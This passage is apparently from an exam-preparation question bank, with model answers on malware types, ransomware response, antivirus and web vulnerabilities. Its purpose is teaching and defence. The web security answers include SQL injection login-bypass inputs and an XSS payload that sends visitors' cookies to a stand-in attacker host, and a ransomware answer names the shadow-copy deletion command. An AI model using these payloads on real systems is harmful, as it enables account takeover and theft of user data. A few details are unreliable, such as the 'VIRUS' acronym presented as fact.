   - It survives reinstalling the operating system, and firmware bootkits survive replacing the hard disk.
   - Examples: TDL4/Alureon, Rovnix, LoJax (a UEFI bootkit).
   - Defence: UEFI Secure Boot, which verifies the digital signature of the bootloader; TPM-based measured boot; and keeping firmware updated.

   - Relationship: a bootkit is a rootkit that has moved lower in the stack. The lower the malware sits, the harder it is to detect — which is why boot-level integrity verification matters.

## 11. Suppose your computer system is attack by a VIRUS and it's also copy into the six neighbor computer. Then it encrypts your all data in your all data in your system so that you can’t detect your data. What is the name of the VIRUS, how can you detect it? *[BITAC Assistant Maintenance Engineer (ICT) 2021 CMPCT 821 (ET: BUET)]*

Answer: The described behaviour — self-copying to neighbouring computers on the network AND encrypting all data — identifies it as a ransomware worm, most characteristically WannaCry (also called WannaCrypt).

   Why the classification fits
   - Self-propagation to six neighbouring computers without user action is worm behaviour, not virus behaviour. WannaCry used the EternalBlue exploit against the SMBv1 protocol to spread automatically across the LAN.
   - Encrypting all data so it cannot be read is ransomware behaviour.
   - The combination — a self-spreading encryptor — is exactly the WannaCry pattern of May 2017, which reached 200,000 machines in 150 countries within days.
   - Other examples of the same class: NotPetya, Bad Rabbit.

   How to detect it
   - Ransom note — a text file or changed desktop wallpaper demanding payment appears in every folder.
   - File extensions changed — files renamed to `.wncry`, `.locked`, `.encrypted` or similar, and no longer opening.
   - Sudden very high disk activity as thousands of files are read, encrypted and rewritten.
   - Shadow copies deleted — `vssadmin delete shadows` is a signature action, visible in Windows event logs.
   - Unusual internal network traffic, especially SMB scanning on port 445 to neighbouring hosts.
   - Antivirus / EDR alerts on known signatures and on mass-file-modification behaviour.
   - Outbound connections to command-and-control servers or Tor.
   - Users reporting they cannot open files — often the first real signal.

   Immediate response
   - Disconnect infected machines from the network at once to stop lateral spread — this is the single most important action.
   - Do not power off if forensic evidence in memory is needed; isolate instead.
   - Identify the strain, restore from clean OFFLINE backups, patch the exploited vulnerability (MS17-010 for WannaCry), reset credentials, and report to the authorities.
   - Do not pay. Payment funds further attacks and does not reliably return the data.

   Prevention
   - Prompt patching, disabling SMBv1, network segmentation, offline and immutable backups with tested restores, least privilege, and email filtering.

## 12. ‘Trojan Horse’ এর একটি বৈশিষ্ট্য লিখুন। *[DMLC Assistant Teacher (ICT) 2021 CMPCT 825 (ET: N/A)]*

    Answer: (Answered in English, as required for IT topics.)

    The defining characteristic
    - A **Trojan horse disguises itself as legitimate, useful software**, so the user installs and runs it **voluntarily** — and **it does not self-replicate**.
    - That one sentence is the whole answer. Everything below expands on it.

    What follows from that characteristic
    - **It does not attach itself to other files** the way a virus does, and **it does not spread across the network by itself** the way a worm does. It has no mechanism of its own for spreading at all.
    - It therefore depends entirely on **social engineering** — a person must be persuaded to download and run it. It arrives as a free game, a cracked application, a "codec" needed to play a video, a fake software update, or an email attachment.
    - It usually **delivers the promised function as well**, which is what keeps the victim from becoming suspicious. The free game really does run.
    - Its real payload runs hidden in the background: opening a **backdoor** for remote access, stealing credentials, **logging keystrokes**, taking screenshots, enrolling the machine in a botnet, or downloading further malware.
    - The name comes from the Greek story of the wooden horse at Troy — a gift accepted willingly, with soldiers hidden inside.

    Where it sits among the three kinds of malware

| | Virus | Worm | **Trojan horse** |
|---|---|---|---|
| Attaches to a host file? | yes | no | **no** |
| Self-replicates? | yes | yes | **no** |
| Spreads by itself? | no, needs the file to be run | **yes**, over the network | **no, the user must run it** |
| Main technique | infection | exploitation of a vulnerability | **deception** |

    Common types of Trojan
    - **Backdoor Trojan** (remote access, a RAT), **banking Trojan** (Zeus, Emotet), **downloader**, **spy / keylogger**, **rootkit Trojan**, **fake antivirus (scareware)**.

    Points to note
    - This is why **user awareness is the primary defence** against Trojans. A firewall and antivirus help, but the attack succeeds at the moment a person chooses to run the file — install only from official sources, and never from a cracked-software site.
    - If the question wants only **one** characteristic, say: *it pretends to be legitimate software and relies on the user running it, and it cannot replicate itself.*

## 13. Malware বলতে কী বুঝানো হয়? উদাহরণসহ সংক্ষেপে বর্ণনা করুন। *[41th BCS 2021 CMPCT 883 (ET: N/A)], [BPSC Sub-Assistant Maintenance Engineer 13.10.2022 (ET: N/A)]*

Answer: Malware (malicious software) is any program or code deliberately written to damage, disrupt or gain unauthorised access to a computer system, network or data.

    Types with examples

    | Type | Description | Example |
    |---|---|---|
    | Virus | Attaches to a host file, replicates when that file runs | CIH, Melissa |
    | Worm | Standalone, spreads across networks by itself | Conficker, Blaster |
    | Trojan horse | Disguised as legitimate software; does not self-replicate | Zeus, Emotet |
    | Ransomware | Encrypts data and demands payment | WannaCry, LockBit |
    | Spyware | Secretly monitors activity and steals information | Keyloggers, Pegasus |
    | Adware | Displays unwanted advertisements, often bundled with free software | Various browser toolbars |
    | Rootkit | Hides itself and maintains privileged access | TDL4, LoJax |
    | Botnet malware | Turns the machine into a remotely controlled bot | Mirai |
    | Keylogger | Records every keystroke including passwords | — |
    | Fileless malware | Runs in memory only, leaving no file to scan | PowerShell-based attacks |

    How malware spreads
    - Phishing email attachments, malicious links and downloads, pirated and cracked software, infected USB drives, drive-by downloads from compromised websites, and exploitation of unpatched vulnerabilities.

    Protection
    - Updated antivirus and EDR, prompt patching, firewall, email filtering, avoiding pirated software, scanning removable media, least privilege, regular offline backups, and user awareness training.

   ম্যালওয়্যারের প্রকারভেদ
   ![The main malware types: virus, worm, trojan horse, ransomware, spyware, adware, rootkit and botnet](images/malware-types-gfg.webp)

   ***Malware** (malicious software) হলো যে কোনো প্রোগ্রাম যা ক্ষতি করার উদ্দেশ্যে লেখা। উদাহরণ — **Virus** (ফাইলের সঙ্গে জুড়ে ছড়ায়), **Worm** (নিজেই নেটওয়ার্কে ছড়ায়), **Trojan** (উপকারী সফটওয়্যারের ছদ্মবেশে আসে), **Ransomware** (ফাইল এনক্রিপ্ট করে মুক্তিপণ চায়), **Spyware** (গোপনে তথ্য পাঠায়), **Rootkit** (নিজেকে লুকিয়ে রাখে)। (Diagram: GeeksforGeeks, "Types of Malware".)*

## 14. Define component of computer virus. *[BREB Assistant General Manager (IT) 2021 CMPCT 934 (ET: N/A)]*

Answer: A computer virus is built from three functional components.

    (a) Infection mechanism (infection vector)
    - The part that finds new targets and inserts a copy of the virus into them.
    - It searches for suitable host files — executables, documents with macros, or the boot sector — and attaches the viral code, usually modifying the entry point so the virus runs first.
    - This is the only component every virus MUST have; it is what makes it a virus rather than any other malware.

    (b) Trigger (logic bomb)
    - The condition that decides WHEN the payload activates.
    - It may be a date (the Michelangelo virus activated on 6 March), a number of executions, the presence of a particular file, or a user action.
    - Until the trigger fires, the virus only spreads quietly, which maximises how far it travels before being noticed.

    (c) Payload
    - The actual damaging action: deleting or corrupting files, encrypting data, stealing information, displaying messages, opening a backdoor, or degrading performance.
    - The payload is OPTIONAL — some viruses only replicate and cause harm merely through resource consumption.

    Typical life cycle
    ```
    Dormant phase → Propagation phase → Triggering phase → Execution phase
    ```
    - Dormant: idle, waiting. Propagation: copying itself into other files. Triggering: the activation condition is met. Execution: the payload runs.

    - Some viruses add a fourth component, a concealment mechanism — encryption, polymorphism or stealth techniques — to evade antivirus detection.

## 15. দুটি এন্টিভাইরাস সফটওয়্যার এর নাম লিখ। *[BPSC Ministry of Women and Children Affairs Computer Trainer 2021 CMPCT 945 (ET: N/A)]*

    Answer: (Answered in English, as required for IT topics.) Two antivirus software:

    - **Kaspersky Anti-Virus**
    - **Norton AntiVirus** (NortonLifeLock, formerly Symantec)

    Other well-known antivirus software

| Product | Note |
|---|---|
| **Windows Defender / Microsoft Defender** | built into Windows, free, now a capable product |
| **Avast**, **AVG** | popular free editions |
| **Bitdefender** | consistently high detection scores in independent tests |
| **McAfee** | long-established, common on pre-installed laptops |
| **ESET NOD32** | light on system resources |
| **Malwarebytes** | strong at cleaning an already-infected machine |
| **Trend Micro**, **Sophos**, **F-Secure** | widely used in business |

    How antivirus software actually works
    - **Signature-based detection** — compares each file against a database of known malware fingerprints. Accurate for known threats, useless against new ones, and needs very frequent updates.
    - **Heuristic analysis** — looks for suspicious **code patterns** rather than an exact match, so it can catch new variants of a known family.
    - **Behavioural monitoring** — watches what a program actually **does** while running. A program that starts encrypting files in bulk is stopped, even if it has never been seen before. This is the main defence against zero-day malware.
    - **Sandboxing** — runs a suspicious file in an isolated environment and observes it safely before letting it touch the real system.
    - **Real-time (on-access) protection** — scans every file as it is opened, downloaded or executed, instead of only during a scheduled scan.
    - **Cloud lookup** — checks a file's hash against a continuously updated cloud reputation database.

    The modern successor — EDR
    - Business products are now called **EDR (Endpoint Detection and Response)**. Beyond blocking known malware they add **continuous recording** of endpoint activity, **threat hunting**, and **automated response** such as isolating an infected machine from the network.

    Points to note
    - No antivirus is sufficient on its own. It must sit alongside **patching, least privilege, backups and user awareness**.
    - Never run two real-time antivirus products at once — they interfere with each other and can leave the machine less protected, not more.

## 16. কম্পিউটার ভাইরাস, ওয়ার্ম এবং ট্রোজান হর্স এর মধ্যে পার্থক্য লিখ। *[PGCL Sub Assistant Engineer (CSE) 2021 CMPCT 947 (ET: BUET)]*

Answer:

    | Point | Virus | Worm | Trojan Horse |
    |---|---|---|---|
    | Self-replication | Yes, into other files | Yes, across the network | No |
    | Host file needed | Yes | No — standalone | No — it IS the program |
    | User action needed | Yes, must run the infected file | No, spreads automatically | Yes, user must install it |
    | Spread speed | Slow | Very fast | Depends on how many people are tricked |
    | Spread method | Infected files, USB, email attachment | Exploits network/OS vulnerabilities | Social engineering — disguised as useful software |
    | Main damage | Corrupts or deletes files | Consumes bandwidth and resources; installs payload | Backdoor, credential theft, spying |
    | Detection | Antivirus signature | Unusual network traffic | Behaviour monitoring |
    | Examples | CIH, Melissa | Conficker, Blaster, Morris | Zeus, Emotet, fake antivirus |

    The single distinguishing question for each
    - Virus — does it attach to another file and need that file to be run? Yes.
    - Worm — does it copy itself to other machines with no human involved? Yes.
    - Trojan — does it pretend to be something useful, and does it fail to spread on its own? Yes.

    Practical consequence for defence
    - Against viruses: antivirus and user caution with files.
    - Against worms: patching, because they exploit specific known vulnerabilities.
    - Against Trojans: user awareness and controlling what software may be installed.

   তিনটির পার্থক্য
   ![Virus, worm and trojan shown among the malware types with their distinguishing behaviour](images/malware-types-gfg.webp)

   ***Virus** — হোস্ট ফাইলের সঙ্গে জুড়ে থাকে, ব্যবহারকারী ফাইলটি চালালে তবেই ছড়ায়। **Worm** — স্বাধীন প্রোগ্রাম, নিজে নিজেই নেটওয়ার্কে ছড়িয়ে পড়ে, ব্যবহারকারীর সাহায্য লাগে না। **Trojan Horse** — ছড়ায় না, উপকারী সফটওয়্যারের ছদ্মবেশে ব্যবহারকারীকে দিয়েই ইনস্টল করায়, তারপর পেছনের দরজা খুলে দেয়। (Diagram: GeeksforGeeks, "Types of Malware".)*

## 17. Write down possible threats to a computer systems and how to provide security? *[BTRC Assistant Director (Technical) 2019 CMPCT 1146 (ET: N/A)]*

Answer:

    (a) Possible threats

    Malware threats
    - Virus, worm, Trojan horse, ransomware, spyware, adware, rootkit, keylogger, botnet.

    Network threats
    - DoS and DDoS, Man-in-the-Middle, packet sniffing, ARP and DNS spoofing, session hijacking, unauthorised access.

    Application and web threats
    - SQL injection, cross-site scripting, CSRF, buffer overflow, zero-day exploits.

    Human threats
    - Phishing and social engineering, insider misuse, weak or shared passwords, careless handling of data.

    Physical threats
    - Theft of equipment, unauthorised physical access, fire, flood, power failure, hardware failure.

    Data threats
    - Data breach, data loss, unauthorised modification, accidental deletion.

    (b) How to provide security

    Technical controls
    - Firewall and IPS at the network boundary and between segments.
    - Antivirus / EDR on every endpoint, kept updated.
    - Patch management — apply OS and application security updates promptly; unpatched systems are the most common entry point.
    - Encryption of data at rest and in transit.
    - Multi-factor authentication and strong password policy.
    - Access control on the principle of least privilege, with regular access review.
    - Network segmentation so a breach in one zone cannot spread.
    - Email and web filtering.
    - Regular backups, following the 3-2-1 rule with tested restores and at least one offline copy.

    Physical controls
    - Locked server rooms, biometric access, CCTV, UPS and generator, fire suppression, environmental monitoring.

    Administrative controls
    - Written security policy, user awareness training, incident response plan, regular VAPT and audit, vendor security assessment, and a documented disaster recovery plan.

    - Guiding principle: defence in depth. No single control is sufficient, so layers are combined so that the failure of one does not expose the whole system.

## 18. What protection do you provide for your computer from malware? *[Bangladesh Bank Assistant Programmer 2019 CMPCT 1155 (ET: DU)]*

Answer: Malware protection works best as several layers, not one product.

    (a) Software protection
    - Install antivirus / anti-malware and keep its definitions updated automatically. Enable real-time scanning.
    - Enable the firewall — the built-in Windows or Linux firewall catches outbound connections a Trojan makes to its controller.
    - Keep everything patched — the operating system, browser, Java, PDF reader and Office. Most infections exploit a vulnerability for which a patch already existed.
    - Use a modern browser with safe-browsing enabled and an ad/script blocker.

    (b) Safe usage habits
    - Do not open unexpected email attachments or links, even from a known sender — their account may be compromised.
    - Download software only from official sources. Never use cracked or pirated software; it is one of the most common malware carriers.
    - Scan USB drives before opening them, and disable autorun.
    - Verify before enabling macros in Office documents.
    - Check the URL before entering credentials.

    (c) System configuration
    - Run as a standard user, not administrator, for daily work. Malware then cannot install system-wide.
    - Enable UAC so privilege elevation requires explicit approval.
    - Disable unnecessary services and ports.
    - Use strong unique passwords with a password manager, and enable multi-factor authentication.
    - Encrypt the disk so data is protected if the machine is stolen.

    (d) Backup and recovery
    - Keep regular backups, with at least one copy offline or immutable. This is the only reliable defence against ransomware.
    - Test restores periodically — an untested backup is only an assumption.

    (e) Monitoring
    - Watch for symptoms: sudden slowness, unexpected pop-ups, unknown programs starting, high disk or network activity, and disabled antivirus.

    - The most effective single measure remains prompt patching combined with not running unknown software — technology cannot fully compensate for a user who chooses to run a malicious file.

## 19. Describe five types of malware threats and mention five known countermeasures. *[Combined 3 Banks Assistant Programmer 2018 CMPCT 1197-1198 (ET: N/A)]*

Answer:

    (a) Five types of malware threat

    1. Virus
    - Attaches itself to a legitimate file and replicates when that file is executed. Corrupts or deletes data.
    - Requires user action and a host file. Example: CIH, Melissa.

    2. Worm
    - A standalone program that copies itself across networks automatically by exploiting vulnerabilities, with no user involvement.
    - Consumes bandwidth heavily and spreads extremely fast. Example: Conficker, Blaster.

    3. Trojan horse
    - Disguised as legitimate software so the user installs it voluntarily. Does not self-replicate.
    - Opens backdoors, steals credentials, logs keystrokes. Example: Zeus, Emotet.

    4. Ransomware
    - Encrypts the victim's data and demands payment for the key. Modern variants also steal the data first and threaten to publish it.
    - Example: WannaCry, LockBit.

    5. Spyware / Keylogger
    - Secretly monitors the user, recording keystrokes, screenshots, browsing history and credentials, and sends them to the attacker.
    - Often bundled with free software. Example: various banking keyloggers, Pegasus.

    (b) Five known countermeasures

    1. Antivirus and EDR with real-time protection
    - Signature, heuristic and behavioural detection on every endpoint, with automatic definition updates.

    2. Patch management
    - Prompt application of OS and software security updates. Worms and most exploits depend on a known unpatched vulnerability.

    3. Firewall and network segmentation
    - Blocks unauthorised inbound access and outbound command-and-control traffic; segmentation limits how far malware can spread after a breach.

    4. Regular offline backups with tested restores
    - The 3-2-1 rule: three copies, two media types, one off-site. This is the only reliable recovery from ransomware.

    5. User awareness training and least privilege
    - Most malware arrives through a person opening something. Training plus running users as non-administrators prevents both the initial click and the system-wide installation that would follow.

    - Additional controls: email and web filtering, application whitelisting, multi-factor authentication, disabling macros by default, and removable media control.

   Five types, five answers
   ![The malware families — virus, worm, trojan, ransomware, spyware, rootkit, adware, botnet](images/malware-types-gfg.webp)

   *Five types: **virus, worm, trojan, ransomware, spyware**. Five countermeasures: updated **anti-malware** with real-time scanning; **patching** the OS and applications promptly; **email and web filtering** to stop the delivery; **least privilege** so malware cannot install itself system-wide; and **offline, tested backups**, which are the only reliable answer to ransomware. (Diagram: GeeksforGeeks, "Types of Malware".)*

## 20. Define ransomware attack. *[NESCO Manager (Software) 2018 CMPCT 1209 (ET: N/A)]*

Answer: A ransomware attack is a cyber attack in which malware encrypts the victim's files or locks the entire system, making the data inaccessible, and the attacker then demands a ransom — usually in cryptocurrency — in exchange for the decryption key.

    How the attack proceeds
    - Infection — arrives through a phishing attachment, a malicious link, an unpatched vulnerability, or a compromised RDP session with a weak password.
    - Establish and spread — gains persistence and moves laterally across the network to maximise damage.
    - Exfiltrate — modern ransomware steals the data BEFORE encrypting it.
    - Encrypt — files are encrypted with strong cryptography, and shadow copies and backups are deleted.
    - Extort — a ransom note appears demanding payment, usually with a deadline.

    Types
    - Crypto ransomware — encrypts files (the common form).
    - Locker ransomware — locks the whole screen or device without encrypting files.
    - Double extortion — encrypt AND threaten to publish the stolen data, so backups alone do not remove the leverage.
    - RaaS (Ransomware as a Service) — kits sold to less skilled criminals, which is why attack volume has grown so fast.

    Impact
    - Operational shutdown, financial loss, data breach, regulatory penalties and reputational damage.

    Prevention and response
    - Prevention: offline and immutable backups with tested restores, prompt patching, email filtering, EDR, network segmentation, least privilege, MFA, and disabling unnecessary RDP.
    - Response: isolate infected machines immediately, do not pay, identify the strain, restore from clean backups, patch the entry point, reset credentials and report to the authorities.

## 21. c) What is a computer virus? Name of the two software that are used to prevent the virus. *[Ministry of Finance Programmer 2013 CMPCT 1272 (ET: N/A)]*

Answer:

    (a) Computer virus
    - A malicious program that attaches itself to a legitimate file or program and replicates by copying itself into other files, damaging data or disrupting the system.
    - It cannot execute on its own — the infected host file must be run first.
    - VIRUS stands for Vital Information Resources Under Seize.
    - Types: boot sector virus, file infector, macro virus, polymorphic virus, resident virus, multipartite virus.
    - Symptoms: slow performance, frequent crashes, unexpected pop-ups, files changing size or disappearing, and unusually high disk activity.

    (b) Two software used to prevent viruses
    - Kaspersky Anti-Virus
    - Norton Antivirus (Symantec)

    Other antivirus software
    - Windows Defender (built into Windows), Avast, AVG, Bitdefender, McAfee, ESET NOD32, Malwarebytes, Trend Micro, Sophos.

    How antivirus prevents infection
    - Real-time scanning of files as they are opened, downloaded or executed.
    - Signature detection against a database of known malware, updated frequently.
    - Heuristic and behavioural analysis to catch new and modified variants.
    - Quarantine and removal of infected files.
    - Web and email protection, blocking malicious sites and attachments before they reach the user.

## 22. What is the difference between virus and ransomeware? 5 *[Ministry of Food Database Manager 29.11.2022 (ET: BPSC)]*

Answer: Both are malware (malicious software). A virus attaches itself to a host file and spreads by copying itself to damage or change data. Ransomware locks or encrypts the victim's files and demands money (a ransom) to give them back.

Virus
- A virus is malicious code that attaches itself to a program or document.
- It runs when the user opens that host file.
- Then it copies itself into other files and drives. This is called self-replication.
- Its damage varies: deleting files, corrupting data, slowing the system.
- Example: ILOVEYOU (2000), CIH (Chernobyl) virus.

Ransomware
- Ransomware is malware made for extortion.
- It encrypts the victim's files (or locks the whole screen).
- A ransom note asks for payment, usually in cryptocurrency, for the decryption key.
- Modern groups also steal the data first and threaten to publish it (double extortion).
- Example: WannaCry (2017), Ryuk, LockBit.

| Point | Virus | Ransomware |
|---|---|---|
| Main goal | Damage, change or destroy data | Earn money by extortion |
| How it acts | Infects and corrupts files | Encrypts or locks files |
| Self-replication | Yes, copies itself to other files | Usually no; spreads by phishing, exploits or a worm part |
| Needs a host file | Yes | No; it is a standalone program |
| Visibility | Often hides quietly | Announces itself with a ransom note |
| Payment demand | No | Yes |
| Recovery | Antivirus can clean files | Restore from a clean backup; decryption is often impossible |

Simple example
- A virus in a pirated game infects other `.exe` files on your PC.
- Ransomware turns `report.docx` into `report.docx.locked` and shows "Pay 0.1 BTC in 72 hours".

Points to note
- Ransomware is a type of malware, not a type of virus. Some ransomware uses a virus or worm to spread (WannaCry used a worm).
- Best defence against ransomware: regular offline backups, patching, email filtering.
- Paying the ransom does not guarantee the key, so it is not advised.

## 23. ৪(গ) কম্পিউটার ভাইরাস কী? কম্পিউটার ভাইরাস আক্রান্ত হওয়ার লক্ষন সমূহ লিখুন । ১+৪=৫ *[15th NTRCA Lecturer (Business Management Institute) (Computer Operation ICT) 2019]*

Answer: (Answered in English, as required for IT topics.) A computer virus is a small harmful program that attaches itself to a normal file or program, copies itself into other files when that file runs, and damages data or disturbs the system. An infected computer shows signs such as slow speed, crashes, strange pop-ups, missing files and disabled antivirus.

What a computer virus is (1 mark)
- A virus is a type of `malware` (malicious software).
- It needs a `host`: it hides inside a normal file (`.exe`, a Word macro, the boot sector).
- It does nothing until the user runs that host file. Then it becomes active and copies itself into other files (`self-replication`).
- It spreads through USB drives, email attachments, pirated software and downloads.
- Example: a cracked game carries a virus. When you run the game, the virus infects other `.exe` files on the disk.

```
  infected file runs
          |
          v
  virus code loads into memory
          |
     +----+-----------------+
     v                      v
  copies itself          runs its payload
  into other files       (delete, corrupt, slow down)
```

Symptoms of a virus-infected computer (4 marks)
- Slow performance: the computer starts and runs much slower than before, because the virus runs hidden processes that use CPU and RAM.
- Frequent crashes and freezes: programs stop responding, or the system restarts or shows a blue screen by itself.
- Unwanted pop-ups and fake alerts: advertisements or fake "your PC is infected" messages appear again and again.
- Browser changes: the homepage or default search engine changes, new toolbars appear, or the browser opens sites you did not ask for.
- Missing or damaged files: files disappear, cannot be opened, change size, or get strange new names or extensions.
- Unknown programs: new programs or icons appear that you never installed, or programs start on their own.
- Antivirus stops working: the antivirus or firewall is turned off, or its updates fail.
- High disk and network activity: the hard disk light blinks and the internet is busy even when you are doing nothing.
- Low free space: storage fills up quickly because the virus makes copies of itself.
- Strange messages from your account: friends get emails or messages you never sent.

Points to note
- One symptom alone may have a normal cause (an old disk, a full drive). Several symptoms together point strongly to a virus.
- No symptom does not always mean no virus. Some malware hides very well.
- What to do: disconnect from the network, run a full antivirus scan (in Safe Mode if needed), and restore from a clean backup.
- VIRUS is often expanded as "Vital Information Resources Under Seize".

## 24. Suppose your workstation affect ransomware attack so what five step you take to mitigate this problem *[Sonali Bank Assistant Database Administrator 09.01.2026]*

Answer: First isolate the infected workstation from the network, then report the incident, identify the ransomware and how far it has spread, remove it and restore the data from a clean backup, and finally fix the weakness that let it in. Never pay the ransom as the first choice.

Ransomware is malware that encrypts (locks) the files on a computer and demands money, usually in cryptocurrency, to give the decryption key.

Five steps to mitigate the attack

Step 1: Isolate the workstation
- Pull out the network cable and turn off Wi-Fi and Bluetooth at once.
- This stops the ransomware from spreading to shared folders, servers and other PCs.
- Do not switch the PC off or restart it if you can avoid it: memory holds evidence, and some ransomware does more damage on restart.

Step 2: Report and inform
- Tell the IT security team or incident response team and your manager immediately.
- In a bank, the incident is also reported to the bank's CISO and, if required, to Bangladesh Bank and the national CERT (BGD e-GOV CIRT).
- Note the ransom message, time, file names and what you were doing.

Step 3: Identify and contain
- Find the ransomware type from the ransom note or file extension (the "ID Ransomware" service or the No More Ransom site helps).
- Check other systems and logs to see if it spread. Reset passwords of accounts used on that PC.
- Block the attacker's IP addresses or domains at the firewall.

Step 4: Remove and recover
- Wipe the disk or reinstall the operating system; a "cleaned" PC may still hide malware.
- Restore files from the latest clean, offline backup. Scan the backup before restoring.
- Check for a free decryptor first (the No More Ransom project) if no backup exists.

Step 5: Fix the cause and prevent a repeat
- Patch the operating system and software, update antivirus/EDR.
- Find the entry point (phishing email, weak RDP password, infected USB) and close it.
- Train users, keep regular offline backups (3-2-1 rule), and give users least privilege.

Summary flow
```
Isolate  ->  Report  ->  Identify & contain  ->  Remove & restore  ->  Patch & prevent
```

Points to note
- Paying the ransom does not guarantee the key and funds more crime.
- Offline (air-gapped) backups are the best defence, because ransomware cannot encrypt what it cannot reach.

## 25. Which software steals data and sends it to a remote user? *[BKKB Assistant Programmer 21.08.2026]*

Answer: Spyware. It is malicious software that hides on a computer, secretly collects the user's data and sends it to a remote person (the attacker) without the user's knowledge.

What spyware does
- Records keystrokes (a keylogger), so it can steal passwords and PINs.
- Takes screenshots, reads browsing history, emails and files.
- Can switch on the camera or microphone.
- Sends all the collected data over the internet to the attacker's server.

How it gets in
- Free software or cracked apps that hide spyware inside.
- Phishing emails and fake links.
- Malicious browser extensions.

Related malware

| Malware | Main action |
|---|---|
| Spyware | Secretly collects data and sends it out |
| Keylogger | Records keystrokes (a type of spyware) |
| Trojan horse | Looks useful but opens a hidden backdoor |
| Adware | Shows unwanted ads, may track the user |
| Ransomware | Encrypts files and asks for money |

Points to note
- A Remote Access Trojan (RAT) can also steal data, but the software whose main job is spying and sending data out is spyware.
- Protection: anti-malware software, updates, no cracked software, care with links and attachments.

## 26. What is computer virus? Write three antivirus software names? *[The Security Printing Corporation (Bangladesh) Ltd. Sub Assistant Maintenance Engineer 15.01.2022]*

Answer: A computer virus is a harmful program that attaches itself to a normal file or program, makes copies of itself and spreads to other files and computers when that file is run. Three antivirus software names are Kaspersky, Bitdefender and Microsoft Defender.

What a computer virus is
- It is a type of malware (malicious software).
- It needs a host, such as an `.exe` file, a Word document with macros or the boot sector of a disk.
- It stays inactive until the user opens or runs the infected file.
- After that it copies itself into other files. This is called self-replication.

How it spreads
- USB drives and other removable disks.
- Email attachments.
- Pirated software and files from unsafe websites.
- Shared folders in a network.

What harm it does
- Deletes or damages files.
- Makes the computer slow or makes it crash again and again.
- Steals data or opens the way for other malware.

Three antivirus software

| Name | Note |
|---|---|
| Kaspersky | Paid security software for home and office use |
| Bitdefender | Has free and paid versions |
| Microsoft Defender | Built into Windows 10 and Windows 11 |

Other correct names: Norton, Avast, AVG, McAfee, ESET NOD32.

How an antivirus works
- It scans files and compares them with a list of known virus patterns (signatures).
- It watches how programs behave, so it can also catch new viruses.
- It moves an infected file to quarantine, or cleans or deletes it.

Points to note
- An antivirus must be updated regularly, because new viruses appear every day.
- A virus needs a host file and a user action. A worm needs neither; it spreads through the network by itself.

# Web Security Vulnerabilities (22)

## 1. A login page constructs SQL queries by directly concatenating user-supplied usernames and passwords into SQL statements. Identify and explain the potential security vulnerability, demonstrate with an example how it can be exploited to bypass authentication, and recommend measures to prevent the vulnerability and store passwords securely. *[Combined bank Assistant Programmer / Senior Officer (Assistant Programmer) 31-10-2026]*

   Answer: Directly joining user input into a SQL query creates a **SQL Injection (SQLi)** vulnerability. It lets an attacker change the meaning of the SQL command and bypass login checks or steal database data.

   ![Flow showing how malicious user input alters a database query in a SQL injection attack](images/sql-injection-gfg.webp)

   *How SQL injection alters the intended database query. (Diagram: GeeksforGeeks, "SQL Injection".)*

   1 — Identifying and Explaining the Vulnerability
   When an app builds a query using string concatenation, the database cannot tell the difference between the programmer's SQL code and the user's input. If the user types SQL characters like `'`, `--`, or `OR`, those characters become part of the executed SQL command.

   2 — Authentication Bypass Example
   Suppose the backend builds this query:
   ```sql
   SELECT * FROM users
   WHERE username = '$user' AND password = '$pass';
   ```
   If an attacker enters `' OR '1'='1` as the username (or `admin' --` to comment out the password check), the query becomes:
   ```sql
   SELECT * FROM users
   WHERE username = 'admin' --' AND password = '';
   ```
   Because `--` turns the rest of the line into a comment, the database ignores the password check and logs the attacker in as `admin`.

   3 — How to Prevent SQL Injection
   - **Parameterized Queries (Prepared Statements):** Always use placeholders (`?` or `:name`). The database treats user input strictly as data, never as SQL code.
   - **Input Validation & Least Privilege:** Validate input formats (e.g., length, allowed characters) and give the web app's database account only the minimum permissions it needs (never `DROP` or admin rights).

   4 — How to Store Passwords Securely
   - **Never store plain-text or encrypted passwords:** Encryption is two-way; if the key leaks, all passwords leak.
   - **Use Salted Slow Hashing:** Hash passwords with a strong, slow algorithm such as **Argon2** or **bcrypt** (or `PBKDF2`). Always add a unique random `salt` to each password before hashing so identical passwords produce different hashes and resist rainbow-table attacks.

## 2. Describe the SQL Injection and Cross-Site Scripting (XSS) web security threats and suggest preventive measures for each. *[Officer (IT) 31 Jul 2026 bscs 02 (ET: N/A)]*

Answer:

   (a) SQL Injection
   - A vulnerability where an attacker inserts malicious SQL into a user input field, so the database executes commands the developer never intended. It happens whenever user input is concatenated directly into a query string.

   Example
   ```php
   // Vulnerable code
   $query = "SELECT * FROM users WHERE user_id = '$id'";

   // Attacker enters:  1' OR '1'='1
   // Query becomes:
   SELECT * FROM users WHERE user_id = '1' OR '1'='1'
   ```
   - The condition is always true, so every user record is returned instead of one.

   Impact: authentication bypass, reading the whole database, modifying or deleting records, and in some configurations executing OS commands.

   Prevention
   - Parameterised queries / prepared statements — the single most effective fix. Input is treated strictly as DATA, never as code.
   - Stored procedures with parameters.
   - Whitelist input validation — accept only the expected format.
   - ORM frameworks (Hibernate, Entity Framework) that generate safe queries.
   - Least-privilege database account — the web application must never connect as `root` or `sa`.
   - Generic error messages, so the database structure is not revealed.
   - Web Application Firewall as an additional layer.

   (b) Cross-Site Scripting (XSS)
   - A vulnerability where an attacker injects malicious script into a web page, which then executes in ANOTHER user's browser with that user's privileges.

   Example
   ```html
   <!-- Attacker submits this as a comment -->
   <script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
   ```
   - Every visitor who loads the page sends their session cookie to the attacker.

   Types: Stored (script saved in the database and served to every visitor), Reflected (script comes back in the response to a crafted link), DOM-based (client-side JavaScript writes unsafe data into the DOM).

   Impact: session cookie theft and account takeover, defacement, keylogging, phishing, and redirecting users to malicious sites.

   Prevention
   - Output encoding — HTML-encode all untrusted data before rendering. `<` becomes `&lt;`, so the browser displays it instead of executing it.
   - Input validation and sanitisation using a proven library such as DOMPurify.
   - Content Security Policy (CSP) — restricts which scripts the browser may execute.
   - HttpOnly cookies — JavaScript cannot read them, so stolen scripts cannot steal the session.
   - Avoid `innerHTML` and `eval()`; use `textContent` instead.

   - Key distinction: SQL injection targets the SERVER's database; XSS targets ANOTHER USER's browser.

   Two of the oldest web attacks
   ![An SQL injection attack: malicious SQL typed into a web form becomes part of the application's query and returns data the attacker should never see](images/sql-injection-gfg.webp)

   ***SQL injection** happens because the application builds its query by **pasting user input into a string**. Typing `' OR '1'='1' --` into the username box turns the WHERE clause always-true and logs the attacker in. Prevention: **parameterised queries / prepared statements** (the real fix), input validation, stored procedures, least-privilege database accounts, and a WAF as a second layer. (Diagram: GeeksforGeeks, "SQL Injection".)*

